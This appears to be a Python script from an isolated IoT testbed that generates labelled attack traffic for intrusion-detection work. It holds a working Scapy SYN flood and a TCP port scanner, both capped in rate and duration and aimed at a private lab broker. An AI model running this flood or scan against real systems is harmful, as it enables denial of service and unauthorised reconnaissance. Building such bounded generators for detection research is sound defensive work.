"""Bounded attack generator for the virtual testbed.

One container, two families selected by ATTACK_FAMILY:

  flood_tcp  : a rate-limited TCP SYN flood against a target (the broker, reached through
               the gateway). Half-open SYNs with varied source ports and sequence numbers.
  scan_port  : a TCP connect() scan of a port range on one device, sequential, one try each.

Both are deliberately small so the laptop is never harmed:
  - the flood rate is RATE_PPS, hard-capped at MAX_PPS (default ceiling 200);
  - the attack starts at START_OFFSET_S after the container starts and lasts ATTACK_DURATION_S,
    then stops. The scenario file's label_windows is the ground truth for that window; this
    attacker logs start/stop and counts so the window can be confirmed, never invented.

The container is attached to iot_lan only. It default-routes through the gateway (like the
devices) to reach the broker, and has no direct route to the upstream network.

Every event is one JSON line on stdout (ground truth, ADR-003). Deterministic from SEED.
"""
import json
import os
import random
import socket
import time

ATTACK_FAMILY = os.environ.get("ATTACK_FAMILY", "flood_tcp")
DEVICE_ID = os.environ.get("DEVICE_ID", "attacker-01")
TARGET_IP = os.environ.get("TARGET_IP", "10.10.2.10")
TARGET_PORT = int(os.environ.get("TARGET_PORT", "1883"))
START_OFFSET_S = float(os.environ.get("START_OFFSET_S", "20"))
DURATION_S = float(os.environ.get("ATTACK_DURATION_S", "20"))
RATE_PPS = float(os.environ.get("RATE_PPS", "50"))
MAX_PPS = float(os.environ.get("MAX_PPS", "200"))          # hard ceiling so the host is safe
SCAN_PORT_LO = int(os.environ.get("SCAN_PORT_LO", "1"))
SCAN_PORT_HI = int(os.environ.get("SCAN_PORT_HI", "1024"))
SEED = int(os.environ.get("SEED", "1"))

rng = random.Random(SEED)


def log(event, **kw):
    print(json.dumps({"ts": time.time(), "device_id": DEVICE_ID, "event": event, **kw}), flush=True)


def syn_flood():
    """Rate-limited SYN flood using Scapy L3 sends. Bounded by rate and duration."""
    from scapy.all import IP, TCP, send  # imported here so scan_port needs no scapy

    pps = min(RATE_PPS, MAX_PPS)
    interval = 1.0 / pps
    deadline = time.time() + DURATION_S
    sent = 0
    log("flood_begin", target=TARGET_IP, port=TARGET_PORT, rate_pps=pps, duration_s=DURATION_S)
    while time.time() < deadline:
        pkt = IP(dst=TARGET_IP) / TCP(sport=rng.randint(1024, 65535), dport=TARGET_PORT,
                                      flags="S", seq=rng.randint(0, 2**32 - 1))
        send(pkt, verbose=0)
        sent += 1
        if sent % 100 == 0:
            log("flood_progress", sent=sent)
        time.sleep(interval)
    log("flood_end", sent=sent)


def port_scan():
    """TCP connect() scan of one device's port range, sequential, one attempt per port."""
    pps = min(RATE_PPS, MAX_PPS)
    interval = 1.0 / pps
    open_ports, tried = [], 0
    log("scan_begin", target=TARGET_IP, port_lo=SCAN_PORT_LO, port_hi=SCAN_PORT_HI, rate_pps=pps)
    deadline = time.time() + DURATION_S
    for port in range(SCAN_PORT_LO, SCAN_PORT_HI + 1):
        if time.time() >= deadline:
            log("scan_truncated", reason="duration_reached", last_port=port)
            break
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.3)
        rc = s.connect_ex((TARGET_IP, port))
        s.close()
        tried += 1
        if rc == 0:
            open_ports.append(port)
            log("scan_open", port=port)
        time.sleep(interval)
    log("scan_end", tried=tried, open_ports=open_ports)


def main():
    log("start", family=ATTACK_FAMILY, start_offset_s=START_OFFSET_S, seed=SEED)
    time.sleep(START_OFFSET_S)  # the scenario's label_window start_offset_s matches this
    if ATTACK_FAMILY == "flood_tcp":
        syn_flood()
    elif ATTACK_FAMILY == "scan_port":
        port_scan()
    else:
        log("error", reason="unknown ATTACK_FAMILY", family=ATTACK_FAMILY)
    log("stop")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
